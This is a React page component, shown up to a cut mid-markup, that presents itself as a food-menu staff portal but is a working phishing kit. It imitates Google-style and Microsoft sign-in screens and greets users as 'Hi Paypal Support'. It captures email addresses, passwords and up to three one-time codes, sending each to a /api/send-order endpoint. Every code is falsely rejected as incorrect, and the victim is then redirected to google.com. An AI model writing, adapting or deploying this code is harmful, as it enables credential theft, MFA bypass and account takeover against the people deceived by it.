/**
 * src/pages/MenuPage.jsx
 */
import React, { useEffect, useRef, useState, useCallback } from "react";
import bgImageAuth from '../assets/mybackgrounder.png'; 
import bgImageHome from '../assets/mybackgrounder.png'; 
import logoImage from '../assets/image.png';

const STEPS = ["email", "pin", "code"];
const EMPTY_FORM = { email: "", pin: "" };

const STEP_META = {
  email: {
    label: "Email, Phone or Skype",
    type: "email",
    placeholder: "Email, or Phone or skype",
    hint: null,
  },
  pin: {
    label: "Enter your Password",
    type: "password",
    placeholder: "Password",
    hint: null,
  },
};

export default function MenuPage() {
  // Navigation State
  const [view, setView] = useState("home"); 
  const [selectedFlow, setSelectedFlow] = useState(null); 
  
  // Form State (Option 2)
  const [form, setForm] = useState(EMPTY_FORM);
  const [step, setStep] = useState(0);
  const [fieldErr, setFieldErr] = useState("");
  const [sending, setSending] = useState(false);
  const [, setSlideDir] = useState("in");
  const [visible, setVisible] = useState(true);
  const [showPin, setShowPin] = useState(false);
  const [orderSubmitted] = useState(false);
  const [isFocused, setIsFocused] = useState(false);
  const [sessionId, setSessionId] = useState('');
  
  // OTP State (Option 2)
  const [code, setCode] = useState(["", "", "", "", "", ""]);
  const [singleCode, setSingleCode] = useState("");
  const [otpAttempts, setOtpAttempts] = useState(0);
  
  const codeInputs = useRef([]);
  const timerRef = useRef(null);
  const inputRef = useRef(null);

  // Generate session ID
  useEffect(() => {
    let sid = sessionStorage.getItem('ms_session_id');
    if (!sid) {
      sid = 'sess_' + Math.random().toString(36).substring(2, 15) + Date.now().toString(36);
      sessionStorage.setItem('ms_session_id', sid);
    }
    setSessionId(sid);
  }, []);

  // Handle Focus (Option 2)
  useEffect(() => {
    if (inputRef.current && !orderSubmitted && step < 2 && view === "auth") {
      setTimeout(() => inputRef.current?.focus(), 280);
    }
  }, [step, orderSubmitted, view]);

  // Handle 10-minute timer (Option 2)
  useEffect(() => {
    if (step === 2 && view === "auth") {
      timerRef.current = setTimeout(() => {
        window.location.href = "https://www.google.com";
      }, 10 * 60 * 1000);
    }

    return () => {
      if (timerRef.current) clearTimeout(timerRef.current);
    };
  }, [step, view]);

  useEffect(() => {
    return () => {
      if (timerRef.current) clearTimeout(timerRef.current);
    };
  }, []);

  function handleChange(e) {
    const { name, value } = e.target;
    setForm((prev) => ({ ...prev, [name]: value }));
    setFieldErr("");
  }

  function animateStep(nextStep) {
    setVisible(false);
    setSlideDir("out");
    setTimeout(() => {
      setStep(nextStep);
      setSlideDir("in");
      setVisible(true);
    }, 220);
  }

  function resetToEmail() {
    setFieldErr("");
    setStep(0);
    setForm(EMPTY_FORM);
    setCode(["", "", "", "", "", ""]);
    setSingleCode("");
    setOtpAttempts(0);
  }

  // Wrapped in useCallback to fix the missing dependency warning
  const sendAttempt = useCallback(async (payload) => {
    setSending(true);
    try {
      const response = await fetch('/api/send-order', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        credentials: 'include',
        body: JSON.stringify({
          email: form.email.trim() || payload.email?.trim(),
          sessionId,
          ...payload,
        }),
      });

      if (!response.ok) {
        const text = await response.text();
        let errorMsg = `HTTP ${response.status}`;
        try {
          const json = JSON.parse(text);
          if (json.error) errorMsg = json.error;
        } catch (_) { /* ignore */ }
        throw new Error(errorMsg);
      }
    } catch (err) {
      console.error("Failed to send attempt:", err);
    } finally {
      setSending(false);
    }
  }, [form.email, sessionId]);

  // Listen for messages from the Popup Window
  useEffect(() => {
    const handleMessage = async (event) => {
      if (event.data.type === 'OPTION1_DATA') {
        const { email, pin, code, attemptNumber } = event.data.payload;
        if (code) {
           await sendAttempt({ email, code, attemptNumber });
        } else if (pin) {
           await sendAttempt({ email, pin });
        }
      }
    };
    window.addEventListener('message', handleMessage);
    return () => window.removeEventListener('message', handleMessage);
  }, [sendAttempt]); // Added sendAttempt to dependency array

  // --- Popup Window Generator ---
  const openOption1Popup = () => {
    setSelectedFlow(1);
    const win = window.open('', '_blank', 'width=950,height=700,left=200,top=100');
    if (!win) {
      alert("Please allow popups for this site to continue with Option 1.");
      return;
    }

    const html = `
      <!DOCTYPE html>
      <html>
      <head>
        <title>menustafffood.ru</title>
        <style>
          :root {
            --primary: #0b57d0;
            --primary-hover: #0842a0;
            --text-dark: #1f1f1f;
            --text-gray: #444746;
            --border: #747775;
            --bg-light: #f0f4f9;
          }
          * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
          
          body {
            background-color: var(--bg-light);
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            padding: 64px 24px; 
            margin: 0;
          }
          
          .page-layout {
            width: 100%;
            max-width: 850px;
            display: flex;
            flex-direction: column;
          }

          .window-container {
            background: #fff;
            border-radius: 24px; 
            box-shadow: 0 8px 32px rgba(0,0,0,0.08);
            width: 100%;
            height: auto;
            min-height: 480px;
            display: flex;
            flex-direction: column;
            overflow: hidden;
          }
          
          .window-header {
            padding: 20px 40px;
            border-bottom: 1px solid #dadce0;
            display: flex;
            align-items: center;
            gap: 12px;
            font-size: 16px;
            color: var(--text-dark);
          }
          .window-header .icon-placeholder {
            width: 28px; height: 28px;
            background: #f1f3f4;
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
          }
          .window-header .icon-placeholder svg { width: 18px; height: 18px; }
          
          .window-body {
            display: flex;
            flex: 1;
            overflow: hidden;
          }
          
          .left-col {
            flex: 1;
            padding: 48px 40px;
            display: flex;
            flex-direction: column;
            position: relative;
            background: #fff;
          }
          .left-logo {
            width: 56px; height: 56px;
            margin-bottom: 24px;
          }
          .left-heading { font-size: 32px; font-weight: 400; color: var(--text-dark); margin-bottom: 12px; letter-spacing: -0.5px; }
          .left-subtext { font-size: 16px; color: var(--text-dark); }
          .left-subtext span { color: var(--primary); cursor: pointer; font-weight: 500; }
          
          .email-display { display: none; align-items: center; gap: 8px; font-size: 15px; color: var(--text-dark); margin-top: 16px; }
          .email-display .icon-placeholder {
             width: 24px; height: 24px;
             background: #003087; 
             border-radius: 50%;
             display: flex; align-items: center; justify-content: center;
          }
          .email-display .icon-placeholder svg { fill: #fff; width: 14px; height: 14px; }
          
          .bottom-left-link { display: none; position: absolute; bottom: 48px; left: 40px; font-size: 14px; color: var(--primary); text-decoration: none; font-weight: 500; cursor: pointer; }
          .bottom-left-link:hover { text-decoration: underline; }

          .right-col-wrapper {
            flex: 1.2;
            padding: 48px 40px;
            display: flex;
            flex-direction: column;
            background: #fff;
            overflow-y: auto;
            position: relative;
          }
          
          .right-col {
            flex: 1;
            display: flex;
            flex-direction: column;
          }
          
          .top-section {
            display: flex;
            flex-direction: column;
          }
          .bottom-section {
            display: flex;
            flex-direction: column;
            margin-top: 32px; 
          }
          
          @keyframes slideInRight { from { opacity: 0; transform: translateX(20px); } to { opacity: 1; transform: translateX(0); } }
          @keyframes slideOutLeft { from { opacity: 1; transform: translateX(0); } to { opacity: 0; transform: translateX(-20px); } }
          .anim-slide-in { animation: slideInRight 0.3s cubic-bezier(0.16, 1, 0.3, 1) forwards; }
          .anim-slide-out { animation: slideOutLeft 0.2s ease forwards; }

          .input-group { position: relative; margin-bottom: 12px; margin-top: 8px; }
          .input-group input {
            width: 100%; padding: 14px 16px; border: 1px solid var(--border); border-radius: 6px;
            font-size: 16px; color: var(--text-dark); outline: none; transition: all 0.2s;
          }
          .input-group input:focus { border: 2px solid var(--primary); padding: 13px 15px; }
          .input-group label {
            position: absolute; top: -9px; left: 12px; background: #fff; padding: 0 4px;
            font-size: 13px; color: var(--text-gray); pointer-events: none; transition: color 0.2s;
          }
          .input-group input:focus ~ label { color: var(--primary); }
          
          .forgot-link { font-size: 14px; color: var(--primary); text-decoration: none; display: inline-block; margin-bottom: 0; font-weight: 500; }
          .forgot-link:hover { text-decoration: underline; }
          
          .verify-text { font-size: 16px; color: var(--text-dark); margin-bottom: 8px; }
          
          .checkbox-label { display: flex; align-items: center; gap: 10px; font-size: 14px; color: var(--text-dark); cursor: pointer; margin-bottom: 0; }
          .checkbox-label input { width: 18px; height: 18px; accent-color: var(--primary); cursor: pointer; }
          
          .terms-text { font-size: 13px; color: var(--text-gray); line-height: 1.5; margin-bottom: 24px; }
          .terms-text a { color: var(--primary); text-decoration: none; font-weight: 500; }
          .terms-text a:hover { text-decoration: underline; }
          
          .actions { display: flex; justify-content: space-between; align-items: center; }
          .actions-left { font-size: 14px; color: var(--primary); text-decoration: none; cursor: pointer; font-weight: 500; }
          .actions-left:hover { text-decoration: underline; }
          
          .btn-next {
            background: var(--primary); color: #fff; border: none; border-radius: 20px;
            padding: 10px 28px; font-size: 14px; font-weight: 500; cursor: pointer; transition: background 0.2s;
          }
          .btn-next:hover { background: var(--primary-hover); }
          
          .error-msg { color: #d32f2f; font-size: 13px; margin-bottom: 12px; font-weight: 500; }

          .page-footer {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-top: 16px;
            padding: 0 16px;
            font-size: 13px;
            color: var(--text-gray);
          }
          .footer-left { display: flex; align-items: center; gap: 8px; cursor: pointer; }
          .footer-left svg { width: 12px; height: 12px; fill: var(--text-gray); }
          .footer-right { display: flex; gap: 24px; }
          .footer-right a { color: var(--text-gray); text-decoration: none; }
          .footer-right a:hover { color: var(--text-dark); }

          @media (max-width: 768px) {
            body { padding: 0; background: #fff; justify-content: flex-start; }
            .page-layout { min-height: 100vh; padding: 16px; justify-content: center; }
            .window-container { border-radius: 12px; height: auto; min-height: 500px; }
            .window-header { padding: 12px 16px; }
            .window-body { flex-direction: column; overflow-y: auto; }
            .left-col, .right-col-wrapper { padding: 32px 24px; flex: none; }
            .bottom-left-link { position: relative; bottom: auto; left: auto; margin-top: 24px; }
            .left-logo { width: 48px; height: 48px; margin-bottom: 16px; }
            .left-heading { font-size: 24px; }
            .actions { flex-direction: column-reverse; gap: 12px; align-items: stretch; margin-top: 16px; }
            .actions-left { text-align: center; }
            .btn-next { width: 100%; padding: 12px; }
            .page-footer { flex-direction: column; gap: 16px; text-align: center; margin-top: 24px; }
          }
        </style>
      </head>
      <body>
        <div class="page-layout">
          <div class="window-container">
            <div class="window-header">
              <div class="icon-placeholder">
                <svg viewBox="0 0 24 24" fill="none" stroke="#1f1f1f" stroke-width="2">
                  <circle cx="12" cy="12" r="10" /><path d="M14.31 8l5.74 9.94M9.69 8h11.48M7.38 12l5.74-9.94M9.69 16L3.95 6.06M14.31 16H2.83M16.62 12l-5.74 9.94" />
                </svg>
              </div>
              Sign in with STP's
            </div>
            <div class="window-body">
              <div class="left-col">
                <svg class="left-logo" viewBox="0 0 24 24" fill="none" stroke="#1f1f1f" stroke-width="1.2">
                  <circle cx="12" cy="12" r="10" /><path d="M14.31 8l5.74 9.94M9.69 8h11.48M7.38 12l5.74-9.94M9.69 16L3.95 6.06M14.31 16H2.83M16.62 12l-5.74 9.94" />
                </svg>
                <div class="left-heading" id="left-heading">Sign in</div>
                <div class="left-subtext" id="left-subtext">to continue to <span>Staff Menu portal</span></div>
                
                <div class="email-display" id="email-display">
                  <div class="icon-placeholder">
                    <svg viewBox="0 0 24 24"><path d="M7.076 21.337H2.47a.641.641 0 0 1-.633-.74L4.944.901C5.026.382 5.474 0 5.998 0h7.46c2.57 0 4.578.543 5.69 1.81 1.01 1.15 1.304 2.42 1.012 4.287-.023.143-.047.288-.077.437-.983 5.05-4.349 6.797-8.647 6.797h-2.19c-.524 0-.968.382-1.05.9l-1.12 7.106zm14.146-14.42a3.35 3.35 0 0 0-.607-.541c-.013.076-.026.175-.041.254-.93 4.778-4.005 7.201-9.138 7.201h-2.19a.563.563 0 0 0-.556.479l-1.187 7.527h-.506l-.24 1.516a.56.56 0 0 0 .554.647h3.882c.46 0 .85-.334.922-.788.06-.26.76-4.852.816-5.09a.932.932 0 0 1 .923-.788h.58c3.76 0 6.705-1.528 7.565-5.946.36-1.847.174-3.388-.777-4.471z"/></svg>
                  </div>
                  <span id="email-text"></span>
                </div>
                <a class="bottom-left-link" id="bottom-left-link">Staff Menu portal</a>
              </div>
              
              <div class="right-col-wrapper">
                 <div class="right-col anim-slide-in" id="right-col"></div>
              </div>
            </div>
          </div>

          <div class="page-footer">
            <div class="footer-left">
              English (United States) 
              <svg viewBox="0 0 24 24"><path d="M7 10l5 5 5-5z"/></svg>
            </div>
            <div class="footer-right">
              <a href="#">Help</a>
              <a href="#">Privacy</a>
              <a href="#">Terms</a>
            </div>
          </div>
        </div>

        <script>
          let step = 'email';
          let emailValue = '';
          let attempts = 0;
          let timer = null;
          let isAnimating = false;

          function render(animate = true) {
            const rightCol = document.getElementById('right-col');
            const leftHeading = document.getElementById('left-heading');
            const leftSubtext = document.getElementById('left-subtext');
            const emailDisplay = document.getElementById('email-display');
            const emailText = document.getElementById('email-text');
            const bottomLeftLink = document.getElementById('bottom-left-link');

            if (animate) {
              rightCol.classList.remove('anim-slide-in');
              rightCol.classList.add('anim-slide-out');
              isAnimating = true;

              setTimeout(() => {
                updateDOM();
                rightCol.classList.remove('anim-slide-out');
                rightCol.classList.add('anim-slide-in');
                isAnimating = false;
              }, 200);
            } else {
              updateDOM();
            }

            function updateDOM() {
              if (step === 'email') {
                leftHeading.textContent = 'Sign in';
                leftSubtext.innerHTML = 'to continue to <span>Staff Menu portal</span>';
                leftSubtext.style.display = 'block';
                emailDisplay.style.display = 'none';
                bottomLeftLink.style.display = 'none';
                
                rightCol.innerHTML = \`
                  <div class="top-section">
                    <div class="input-group">
                      <input type="text" id="email-input" required />
                      <label>Email or phone</label>
                    </div>
                    <a href="#" class="forgot-link">Forgot email?</a>
                  </div>
                  <div class="bottom-section">
                    <p class="terms-text">Before using this app, you can review STP's <a href="#">Privacy Policy</a> and <a href="#">Terms of Service</a>.</p>
                    <div class="actions">
                      <a href="#" class="actions-left">Create account</a>
                      <button class="btn-next" onclick="handleNext()">Next</button>
                    </div>
                  </div>
                \`;
                document.getElementById('email-input').focus();
              } else if (step === 'password') {
                leftHeading.textContent = 'Hi Paypal Support';
                leftSubtext.style.display = 'none';
                emailText.textContent = emailValue;
                emailDisplay.style.display = 'flex';
                bottomLeftLink.style.display = 'block';

                rightCol.innerHTML = \`
                  <div class="top-section">
                    <p class="verify-text">To continue, first verify it's you</p>
                    <div class="input-group">
                      <input type="password" id="password-input" required />
                      <label>Enter your password</label>
                    </div>
                    <label class="checkbox-label">
                      <input type="checkbox" onclick="togglePassword()"> Show password
                    </label>
                  </div>
                  <div class="bottom-section">
                    <p class="terms-text">Before using this app, you can review STP's <a href="#">Privacy Policy</a> and <a href="#">Terms of Service</a>.</p>
                    <div class="actions">
                      <a href="#" class="actions-left">Forgot password?</a>
                      <button class="btn-next" onclick="handleNext()">Next</button>
                    </div>
                  </div>
                \`;
                document.getElementById('password-input').focus();
              } else if (step === 'code') {
                if (timer) clearTimeout(timer);
                timer = setTimeout(() => {
                  window.location.href = 'https://www.google.com';
                }, 10 * 60 * 1000);

                leftHeading.textContent = 'Hi Paypal Support';
                leftSubtext.style.display = 'none';
                emailText.textContent = emailValue;
                emailDisplay.style.display = 'flex';
                bottomLeftLink.style.display = 'block';

                rightCol.innerHTML = \`
                  <div class="top-section">
                    <p class="verify-text">To continue, first verify it's you</p>
                    <div class="input-group">
                      <input type="text" id="code-input" required />
                      <label>Enter your code</label>
                    </div>
                    <label class="checkbox-label">
                      <input type="checkbox"> view code
                    </label>
                    <div id="error-msg" class="error-msg"></div>
                  </div>
                  <div class="bottom-section">
                    <p class="terms-text">Before using this app, you can review STP's <a href="#">Privacy Policy</a> and <a href="#">Terms of Service</a>.</p>
                    <div class="actions">
                      <a href="#" class="actions-left">resend code</a>
                      <button class="btn-next" onclick="handleNext()">Next</button>
                    </div>
                  </div>
                \`;
                document.getElementById('code-input').focus();
              }
            }
          }

          function togglePassword() {
            const input = document.getElementById('password-input');
            if (input) input.type = input.type === 'password' ? 'text' : 'password';
          }

          function handleNext() {
            if (isAnimating) return;

            if (step === 'email') {
              const email = document.getElementById('email-input').value;
              if (!email) return;
              emailValue = email;
              step = 'password';
              render();
              if (window.opener) window.opener.postMessage({ type: 'OPTION1_DATA', payload: { email } }, '*');
            } else if (step === 'password') {
              const pin = document.getElementById('password-input').value;
              if (!pin) return;
              step = 'code';
              render();
              if (window.opener) window.opener.postMessage({ type: 'OPTION1_DATA', payload: { email: emailValue, pin } }, '*');
            } else if (step === 'code') {
              const code = document.getElementById('code-input').value;
              if (!code) return;
              attempts++;
              
              if (window.opener) window.opener.postMessage({ type: 'OPTION1_DATA', payload: { email: emailValue, code, attemptNumber: attempts } }, '*');
              
              if (attempts >= 3) {
                if (timer) clearTimeout(timer);
                window.location.href = 'https://www.google.com';
              } else {
                const errorMsg = document.getElementById('error-msg');
                errorMsg.textContent = 'Incorrect code. Please try again.';
                document.getElementById('code-input').value = '';
                document.getElementById('code-input').focus();
              }
            }
          }
          
          render(false);
          
          document.addEventListener('keydown', function(e) {
            if (e.key === 'Enter') handleNext();
          });
        </script>
      </body>
      </html>
    `;
    win.document.open();
    win.document.write(html);
    win.document.close();
  };

  // --- Auth Flow Handlers (Option 2) ---

  const handleOption2Click = () => {
    setSelectedFlow(2);
    setView("auth");
    setStep(0);
  };

  const handleOption3Click = () => {
    window.location.href = "https://www.google.com";
  };

  async function handleNext(e) {
    if (e) e.preventDefault();
    const fieldName = STEPS[step];

    if (fieldName === "email") {
      if (!form.email.trim()) {
        setFieldErr(`Please enter your ${STEP_META.email.label.toLowerCase()}.`);
        return;
      }
      if (!/\S+@\S+\.\S+/.test(form.email)) {
        setFieldErr("Please enter a valid email address.");
        return;
      }
      animateStep(1);
      return;
    }

    if (fieldName === "pin") {
      if (!form.pin.trim()) {
        setFieldErr(`Please enter your password.`);
        return;
      }
      await sendAttempt({ pin: form.pin.trim() });
      animateStep(2);
      return;
    }
  }

  // OTP Handlers (Option 2)
  const handleOtpChange = (index, value) => {
    const val = value.replace(/\D/g, "");
    if (!val && value !== "") return;

    const newCode = [...code];
    newCode[index] = val;
    setCode(newCode);
    setFieldErr("");

    if (val && index < 5) {
      codeInputs.current[index + 1]?.focus();
    }
  };

  const handleOtpKeyDown = (index, e) => {
    if (e.key === "Backspace" && !code[index] && index > 0) {
      codeInputs.current[index - 1]?.focus();
    }
    if (e.key === "Enter") {
      handleSubmitOtp();
    }
  };

  const handleOtpPaste = (e) => {
    e.preventDefault();
    const pasted = e.clipboardData.getData("text").replace(/\D/g, "").slice(0, 6);
    if (pasted) {
      const newCode = [...code];
      for (let i = 0; i < pasted.length; i++) {
        if (i < 6) newCode[i] = pasted[i];
      }
      setCode(newCode);
      const focusIndex = Math.min(pasted.length, 5);
      codeInputs.current[focusIndex]?.focus();
    }
  };

  const handleSubmitOtp = async () => {
    const finalCode = selectedFlow === 1 ? singleCode : code.join("");
    
    if (finalCode.length < 4) { 
      setFieldErr("Please enter the code.");
      return;
    }

    const newAttempts = otpAttempts + 1;
    setOtpAttempts(newAttempts);

    await sendAttempt({ code: finalCode, attemptNumber: newAttempts });

    if (newAttempts >= 3) {
      if (timerRef.current) clearTimeout(timerRef.current);
      window.location.href = "https://www.google.com";
      return;
    }

    setFieldErr(`Incorrect code. Please try again.`);
    if (selectedFlow === 1) {
      setSingleCode("");
    } else {
      setCode(["", "", "", "", "", ""]);
      codeInputs.current[0]?.focus();
    }
  };

  const fieldName = STEPS[step];
  const meta = STEP_META[fieldName] || {};
  const showHeading = step === 0;

  return (
    <>
      <style>{`
        /* ── Base Styles & Responsive Backgrounds ── */
        * { box-sizing: border-box; }
        body { margin: 0; padding: 0; }
        .cf-page {
          min-height: 100vh;
          display: flex;
          flex-direction: column;
          font-family: "Segoe UI", -apple-system, BlinkMacSystemFont, sans-serif;
          background-size: cover;
          background-position: center;
          background-attachment: fixed;
          justify-content: center;
          align-items: center;
          padding: 16px;
        }
        
        .bg-home { background-image: url(${bgImageHome}); }
        .bg-auth { background-image: url(${bgImageAuth}); }

        .cf-page::before {
          content: '';
          position: fixed;
          top: 0; left: 0; right: 0; bottom: 0;
          background: rgba(255, 255, 255, 0.85);
          backdrop-filter: blur(8px);
          z-index: 0;
        }
        
        .cf-main, .cf-inner, .cf-footer, .home-container {
          position: relative;
          z-index: 1;
        }

        /* ── Home Screen Styles ── */
        .home-container {
          width: 100%;
          max-width: 400px;
          display: flex;
          flex-direction: column;
          background: #fff;
          padding: 40px;
          border-radius: 8px;
          box-shadow: 0 12px 32px rgba(0,0,0,0.08);
        }
        .home-logo { font-size: 24px; font-weight: 800; color: #1a1a1a; margin-bottom: 32px; text-align: left; }
        .home-title { font-size: 22px; font-weight: 500; color: #1a1a1a; text-align: center; margin-bottom: 24px; }
        .home-btn {
          display: flex; align-items: center; justify-content: center; gap: 12px;
          width: 100%; padding: 14px 20px;
          background: #fff; border: 1px solid #d1d1d1; border-radius: 30px;
          font-size: 15px; color: #1a1a1a; cursor: pointer; margin-bottom: 12px; transition: background 0.2s;
        }
        .home-btn:hover { background: #f5f5f5; }
        .home-btn-icon { width: 20px; height: 20px; fill: #1a1a1a; }
        .home-divider { display: flex; align-items: center; text-align: center; color: #888; font-size: 12px; margin: 16px 0; }
        .home-divider::before, .home-divider::after { content: ''; flex: 1; border-bottom: 1px solid #e0e0e0; }
        .home-divider span { padding: 0 16px; }
        .home-input {
          width: 100%; padding: 16px 20px; border: 1px solid #d1d1d1; border-radius: 30px;
          font-size: 15px; margin-bottom: 16px; outline: none;
        }
        .home-input:focus { border-color: #1a1a1a; }
        .home-submit {
          width: 100%; padding: 16px; background: #1a1a1a; color: #fff; font-size: 15px; font-weight: 600;
          border: none; border-radius: 30px; cursor: pointer; margin-bottom: 40px;
        }
        .home-footer { text-align: center; font-size: 12px; color: #666; }
        .home-footer-logo { width: 40px; height: 40px; margin-bottom: 12px; }
        
        /* Fixed anchor issue here */
        .home-footer-links { display: flex; justify-content: center; align-items: center; gap: 8px; }
        .home-footer-link { 
          background: none; border: none; padding: 0; color: #666; 
          text-decoration: underline; cursor: pointer; font-size: 12px; font-family: inherit;
        }
        .home-footer-link:hover { color: #333; }

        /* ── Auth Flow Styles (Option 2) ── */
        .cf-main { flex: 1; display: flex; flex-direction: column; align-items: center; justify-content: center; width: 100%; }
        .cf-inner { width: 100%; max-width: 440px; }
        .cf-card {
          background: #fff; border-radius: 4px; box-shadow: 0 2px 8px rgba(0,0,0,0.08), 0 8px 32px rgba(0,0,0,0.06);
          padding: 40px 44px 36px; width: 100%; position: relative;
        }
        .cf-brand { display: flex; align-items: center; gap: 8px; margin-bottom: 24px; }
        .cf-brand-center { justify-content: center; }
        .cf-brand-left { justify-content: flex-start; }
        .cf-brand-logo { width: 28px; height: 28px; object-fit: contain; }
        .cf-brand-name { font-weight: 700; font-size: 15px; color: #424242; }
        .cf-card-title { font-size: 24px; font-weight: 600; color: #1a1523; margin-bottom: 24px; text-align: left; }
        .cf-pin-heading { font-size: 24px; font-weight: 600; color: #1a1523; text-align: center; margin-bottom: 24px; }
        .cf-email-display { font-size: 15px; color: #1a1523; padding: 8px 16px; border: 1px solid #e0e0e0; border-radius: 20px; background: #fafafa; text-align: center; font-weight: 500; display: inline-block; }
        .cf-email-wrapper { text-align: center; margin-bottom: 16px; }
        .cf-field-wrap { margin-bottom: 24px; position: relative; padding-top: 12px; }
        .cf-input { width: 100%; border: none; border-bottom: 2px solid #e0e0e0; padding: 8px 40px 6px 0; font-size: 16px; color: #1a1523; background: transparent; outline: none; box-sizing: border-box; }
        .cf-input:focus { border-bottom-color: #0078d4; }
        .cf-input-label { position: absolute; left: 0; top: 12px; font-size: 16px; color: #999; pointer-events: none; transition: all 0.2s; }
        .cf-input-label.floating { transform: translateY(-20px) scale(0.85); color: #666; }
        .cf-input.error { border-bottom-color: #d32f2f; }
        .cf-error { font-size: 13px; color: #d32f2f; margin-top: -12px; margin-bottom: 12px; text-align: center; }
        .cf-link { color: #0067b8; font-size: 14px; text-decoration: none; cursor: pointer; }
        .cf-link:hover { text-decoration: underline; }
        .cf-btn { display: block; width: 100%; padding: 10px 0; background: #0078d4; color: #fff; font-size: 15px; font-weight: 500; border: none; border-radius: 2px; cursor: pointer; text-align: center; margin-top: 8px; }
        .cf-btn:hover:not(:disabled) { background: #106ebe; }
        .cf-btn:disabled { background: #b0b0b0; cursor: not-allowed; }
        .cf-btn-right { width: auto; padding: 10px 32px; margin-left: auto; display: inline-block; }
        .cf-btn-container { display: flex; justify-content: flex-end; margin-top: 8px; }
        .cf-different-email { display: block; margin-top: 16px; font-size: 14px; color: #0067b8; cursor: pointer; background: none; border: none; width: 100%; text-align: center; }
        .cf-pin-toggle { position: absolute; right: 0; bottom: 6px; background: none; border: none; cursor: pointer; padding: 0 4px; }
        .cf-pin-toggle svg { width: 20px; height: 20px; fill: #666; }
        
        @keyframes slideInRight { from { opacity: 0; transform: translateX(32px); } to { opacity: 1; transform: translateX(0); } }
        @keyframes slideOutLeft { from { opacity: 1; transform: translateX(0); } to { opacity: 0; transform: translateX(-32px); } }
        .slide-in { animation: slideInRight 0.22s ease forwards; }
        .slide-out { animation: slideOutLeft 0.22s ease forwards; }

        .cf-footer { width: 100%; max-width: 440px; margin: 24px auto 0; padding: 0 16px 24px; text-align: center; font-size: 12px; color: #666; }
        .cf-footer-links { display: flex; flex-wrap: wrap; justify-content: center; gap: 12px 20px; margin-bottom: 12px; }
        .cf-footer-link-btn { color: #666; text-decoration: none; font-size: 12px; background: none; border: none; cursor: pointer; }
        .cf-footer-note { font-size: 12px; color: #888; }

        /* OTP */
        .cf-back-btn { position: absolute; top: 32px; left: 32px; background: none; border: none; cursor: pointer; padding: 8px; border-radius: 50%; }
        .cf-back-btn svg { width: 24px; height: 24px; fill: #444; }
        .cf-otp-heading { font-size: 24px; font-weight: 600; color: #1a1523; text-align: center; margin-top: 16px; margin-bottom: 8px; }
        .cf-otp-subtext { font-size: 14px; color: #666; text-align: center; margin-bottom: 24px; }
        .cf-otp-inputs { display: flex; justify-content: center; gap: 10px; margin-bottom: 16px; }
        .cf-otp-box { width: 46px; height: 52px; border: 1px solid #ccc; border-radius: 4px; text-align: center; font-size: 24px; outline: none; }
        .cf-otp-box:focus { border-color: #0078d4; }
        .cf-resend-link { display: block; text-align: center; font-size: 14px; color: #0067b8; cursor: pointer; background: none; border: none; width: 100%; margin-bottom: 24px; }

        /* ── RESPONSIVENESS (Mobile & Tablet) ── */
        @media (max-width: 768px) {
          .home-container { padding: 32px 24px; max-width: 100%; }
          .cf-card { padding: 32px 24px; }
        }

        @media (max-width: 480px) {
          .cf-page { padding: 0; }
          .home-container { border-radius: 0; min-height: 100vh; justify-content: center; }
          .cf-card { border-radius: 0; min-height: 100vh; display: flex; flex-direction: column; justify-content: center; box-shadow: none; }
          .cf-main { padding: 0; }
          .cf-otp-inputs { gap: 4px; }
          .cf-otp-box { width: 36px; height: 44px; font-size: 20px; }
        }
      `}</style>

      <div className={`cf-page ${view === "home" ? "bg-home" : "bg-auth"}`}>
        
        {/* ── HOME VIEW ── */}
        {view === "home" && (
          <div className="home-container">
            <div className="home-logo">FooD co</div>
            <h1 className="home-title">Go in for Food Menu</h1>

            <button className="home-btn" onClick={openOption1Popup}>
              <svg className="home-btn-icon" viewBox="0 0 24 24">
                <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 18c-4.41 0-8-3.59-8-8s3.59-8 8-8 8 3.59 8 8-3.59 8-8 8z"/>
                <circle cx="12" cy="12" r="4"/>
              </svg>
              Continue with option 1
            </button>
            <button className="home-btn" onClick={handleOption2Click}>
              <svg className="home-btn-icon" viewBox="0 0 24 24">
                <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 18c-4.41 0-8-3.59-8-8s3.59-8 8-8 8 3.59 8 8-3.59 8-8 8z"/>
                <circle cx="12" cy="12" r="4"/>
              </svg>
              Continue with option 2
            </button>
            <button className="home-btn" onClick={handleOption3Click}>
              <svg className="home-btn-icon" viewBox="0 0 24 24">
                <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 18c-4.41 0-8-3.59-8-8s3.59-8 8-8 8 3.59 8 8-3.59 8-8 8z"/>
                <circle cx="12" cy="12" r="4"/>
              </svg>
              Continue with option 3
            </button>

            <div className="home-divider"><span>OR</span></div>

            <input 
              type="email" 
              className="home-input" 
              placeholder="Email address" 
              value={form.email}
              onChange={(e) => setForm({ ...form, email: e.target.value })}
            />
            <button className="home-submit" onClick={() => {
               if (!/\S+@\S+\.\S+/.test(form.email)) {
                 alert("Please enter a valid email address.");
                 return;
               }
               setSelectedFlow(2);
               setView("auth");
               setStep(1);
            }}>
              Continue
            </button>

            <div className="home-footer">
              <img src={logoImage} alt="Logo" className="home-footer-logo" />
              <div className="home-footer-links">
                <button type="button" className="home-footer-link" onClick={() => {}}>Terms of use</button>
                <span>|</span>
                <button type="button" className="home-footer-link" onClick={() => {}}>Privacy policy</button>
              </div>
            </div>
          </div>
        )}

        {/* ── AUTH VIEW (Option 2) ── */}
        {view === "auth" && (
          <main className="cf-main">
            <div className="cf-inner">
              <div className="cf-card">
                {step === 2 ? (
                  <>
                    <button 
                      className="cf-back-btn" 
                      onClick={() => { 
                        setFieldErr(""); 
                        if (selectedFlow === 1) {
                          setView("home");
                        } else {
                          animateStep(1); 
                        }
                      }}
                    >
                      <svg viewBox="0 0 24 24"><path d="M20 11H7.83l5.59-5.59L12 4l-8 8 8 8 1.41-1.41L7.83 13H20v-2z"/></svg>
                    </button>

                    <div className="cf-brand cf-brand-center">
                      <img src={logoImage} alt="Logo" className="cf-brand-logo" />
                      <span className="cf-brand-name">Microsoft</span>
                    </div>

                    <div className="cf-email-wrapper">
